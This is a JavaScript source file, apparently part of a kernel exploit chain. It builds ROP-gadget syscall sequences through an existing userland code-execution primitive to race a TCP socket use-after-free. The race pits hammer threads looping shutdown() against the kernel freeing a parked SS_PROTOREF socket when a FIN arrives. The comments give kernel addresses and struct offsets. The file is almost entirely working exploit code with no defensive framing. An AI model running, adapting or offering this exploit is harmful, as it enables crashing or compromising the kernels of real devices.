// probe121 — TCP SS_PROTOREF async close + shutdown peer use (single user
// thread for the free trigger, kernel input context for the actual free).
//
// A closed ESTABLISHED TCP socket is parked by tcp_usr_close: SS_PROTOREF is
// set (0x80ae8278) and sofree returns early, so the struct socket stays
// allocated and S+0x448 still references it. The later inbound FIN/RST frees
// it from tcp_input (tcp_twstart 0x8092ef80 / tcp_close 0x80cea980) in the
// network input context, which races our shutdown(S) loop:
//   shutdown(S) captures L, runs the sockbuf knote loop, then locks L+0xf0 and
//   writes L+0x76. If the input context freed L meanwhile, the lock hits the
//   destroyed mutex -> hang/panic (the sodealloc free also clears S+0x448).
//
// Setup: loopback TCP cli/conn, S = AF_UNIX socketpair end, cmd 0x24 links
// S<->cli, close(cli) parks it, knotes on S widen the shutdown loop, three
// hammer threads loop shutdown(S); main closes conn to deliver the FIN.
//
// WARNING: panic/hang probe.
const P121_PORT = 0x9c50; // 40016, network-order bytes 9c 50
const P121_BUF = 200;
const P121_HAMMERS = 3;

function poc_run() {
  const b = Number(native_context.targets.errno_fn) - OFFSETS.lk_errno;
  const t = native_context.targets;
  const backing = native_context.stage.backing;
  const SOCKPAIR = b + 0x1cb00;
  const NLC = b + 0x1d570;
  const KQUEUE = b + 0x1d2d0;
  const KEVENT = b + 0x1b4b0;
  const THR = b + 0x1d470;
  const THR_EXIT = b + 0x1b6d0;
  const MOV_EDI = native_context.module + 0x25b5a51;
  const STORE_EDI = b + 0x2bc07;
  const WRAP = t.syscall_wrapper;

  const m = (n) => {
    const p = malloc(n);
    for (let i = 0; i < n; i++) write8(p + i, 0);
    return p;
  };
  const emit = (H, words) => {
    for (let i = 0; i < words.length; i++) write64(H + i * 8, words[i]);
  };
  const mkThread = (st, size) => {
    const tls = m(0x40);
    const ct = m(8);
    const pt = m(8);
    const p = m(0x68);
    write64(p, t.pop_rax);
    write64(p + 0x10, st);
    write64(p + 0x18, size);
    write64(p + 0x20, tls);
    write64(p + 0x30, ct);
    write64(p + 0x38, pt);
    return p;
  };

  const sv = m(16);
  const linkbuf = m(16);
  write32(linkbuf + 8, 0xffffffff); // delay -1 (no callout)
  const sa = m(16); // sockaddr_in 127.0.0.1:P121_PORT
  write8(sa, 16);
  write8(sa + 1, 2);
  write16(sa + 2, P121_PORT);
  write32(sa + 4, 0x0100007f);

  const ch = m(0x20);
  write16(ch + 8, -1);
  write16(ch + 10, 1);
  const scratch = m(8);
  const ts2 = m(16);
  write64(ts2, 0);
  write64(ts2 + 8, 2000000);
  const ts5 = m(16);
  write64(ts5, 0);
  write64(ts5 + 8, 5000000);
  const ts10 = m(16);
  write64(ts10, 0);
  write64(ts10 + 8, 10000000);

  const calls = [];
  const nextSlot = () => backing + RESULT_OFF + (calls.length + 1) * 8;
  const sleep = (ptr, tag) => calls.push({ rax: 240, address: WRAP, args: [ptr, 0, 0, 0, 0, 0], tag });

  // raw syscall: rdi from *(u32*)fdSlot when fdSlot != 0, else constant
  const rawSys = (num, fdSlot, rdiConst, rsi, rdx, rcx, tag) => {
    const self = nextSlot();
    const words = [t.pop_rax, num, t.pop_rdi];
    if (fdSlot) words.push(fdSlot, MOV_EDI);
    else words.push(rdiConst);
    words.push(t.pop_rsi, rsi, t.pop_rdx, rdx, t.pop_rcx, rcx, t.pop_r8, 0, t.pop_r9, 0, WRAP, t.pop_rdi, self, t.store_rax);
    calls.push({ raw: words, tag });
  };

  calls.push({ address: SOCKPAIR, args: [1, 1, 0, sv], tag: 'sp' });

  const cliS = nextSlot();
  calls.push({ rax: 97, address: WRAP, args: [2, 1, 0, 0, 0, 0], tag: 'cli' });
  const srvS = nextSlot();
  calls.push({ rax: 97, address: WRAP, args: [2, 1, 0, 0, 0, 0], tag: 'srv' });

  rawSys(92, srvS, 0, 4, 4, 0, 'srv_nonblock'); // fcntl(F_SETFL, O_NONBLOCK)
  rawSys(104, srvS, 0, sa, 16, 0, 'bind');
  rawSys(106, srvS, 0, 1, 0, 0, 'listen');
  rawSys(98, cliS, 0, sa, 16, 0, 'connect');
  const connS = nextSlot();
  calls.push({ raw: [t.pop_rax, 30, t.pop_rdi, srvS, MOV_EDI, t.pop_rsi, 0, t.pop_rdx, 0, t.pop_rcx, 0, t.pop_r8, 0, t.pop_r9, 0, WRAP, t.pop_rdi, connS, t.store_rax], tag: 'accept' });

  // linkbuf[0] = S fd (sv[0]); linkbuf[4] = cli fd
  calls.push({ raw: [t.pop_rdi, sv, MOV_EDI, t.pop_rsi, linkbuf, STORE_EDI], tag: 'lb0' });
  calls.push({ raw: [t.pop_rdi, cliS, MOV_EDI, t.pop_rsi, linkbuf + 4, STORE_EDI], tag: 'lb1' });
  {
    const self = nextSlot();
    calls.push({ raw: [t.pop_rax, 99, t.pop_rdi, -1, t.pop_rsi, 0x20000024, t.pop_rdx, linkbuf, t.pop_rcx, 12, t.pop_r8, 0, t.pop_r9, 0, WRAP, t.pop_rdi, self, t.store_rax], tag: 'link24' });
  }

  // close(cli) -> parks L with SS_PROTOREF (FIN to conn)
  rawSys(6, cliS, 0, 0, 0, 0, 'park_cli');

  // knotes on S (setup thread): widen the shutdown knote loop
  const st0 = m(0xb800);
  const H0 = st0 + 0x2000;
  const w0 = [];
  for (let i = 0; i < P121_BUF; i++) {
    w0.push(
      KQUEUE,
      t.pop_rdi, scratch, t.store_rax,
      t.pop_rdi, sv, MOV_EDI,
      t.pop_rsi, ch, STORE_EDI,
      t.pop_rdi, scratch, MOV_EDI,
      t.pop_rdx, 1, t.pop_rcx, 0, t.pop_r8, 0, t.pop_r9, 0,
      KEVENT,
    );
  }
  w0.push(t.pop_rdi, 0, THR_EXIT);
  emit(H0, w0);
  calls.push({ address: THR, args: [mkThread(st0, 0x2000), 0x68], tag: 'thr_setup' });
  sleep(ts2, 'settle_setup');

  // hammer threads: loop shutdown(S, SHUT_RDWR)
  for (let i = 0; i < P121_HAMMERS; i++) {
    const st = m(0x800);
    const H = st + 0x400;
    emit(H, [
      t.pop_rax, 134,
      t.pop_rdi, sv, MOV_EDI,
      t.pop_rsi, 2,
      t.pop_rdx, 0, t.pop_rcx, 0, t.pop_r8, 0, t.pop_r9, 0,
      WRAP,
      t.pop_rsp, H,
    ]);
    calls.push({ address: THR, args: [mkThread(st, 0x400), 0x68], tag: 'thr_hammer' + i });
  }
  sleep(ts2, 'settle_hammer');

  // close(conn) -> FIN to the parked L -> tcp_twstart/tcp_close frees it
  rawSys(6, connS, 0, 0, 0, 0, 'fin');
  sleep(ts10, 'tail');
  calls.push({ address: t.errno_fn, args: [], tag: 'errno' });

  globalThis.PROBE_OUTPUTS = [
    { tag: 'sv', addr: sv, length: 16 },
    { tag: 'linkbuf', addr: linkbuf, length: 12 },
  ];
  return calls;
}
